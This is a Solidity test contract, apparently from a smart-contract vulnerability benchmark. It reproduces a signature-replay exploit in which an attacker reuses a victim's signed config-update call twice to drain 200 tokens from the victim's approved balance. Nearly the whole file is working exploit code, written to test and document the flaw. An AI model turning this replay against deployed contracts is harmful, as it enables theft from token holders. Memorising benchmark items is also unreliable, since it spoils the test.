// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_268_L00_r1 is ExhibitHarness {
    address internal alice;
    address internal bob;
    bytes32 internal reqId;
    string internal constant CONFIG = "updated-config";
    string internal constant SERVER = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("victim_signature", 1);

        uint256 pk = 0xA11CE;
        alice = vm.addr(pk);
        bob = address(0xB0B);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();

        bytes memory sig = _sign(pk);

        // Alice's legitimate transaction exposes the signature in calldata.
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, reqId, CONFIG, sig);

        uint256 beforeBal = mockToken.balanceOf(alice);

        // Bob replays the exact same signature twice.
        vm.startPrank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, reqId, CONFIG, sig);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, reqId, CONFIG, sig);
        vm.stopPrank();

        uint256 afterBal = mockToken.balanceOf(alice);
        assertEq(beforeBal - afterBal, 200e18, "signature replay did not drain victim");
    }

    function _setup() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Creates a deployment request owned by Alice with status Pickup.
        vm.prank(alice);
        reqId = blueprint.createAgentWithToken(
            projectId, "proposal", workerAddress, "https://server", address(mockToken)
        );
    }

    function _sign(uint256 pk) internal view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
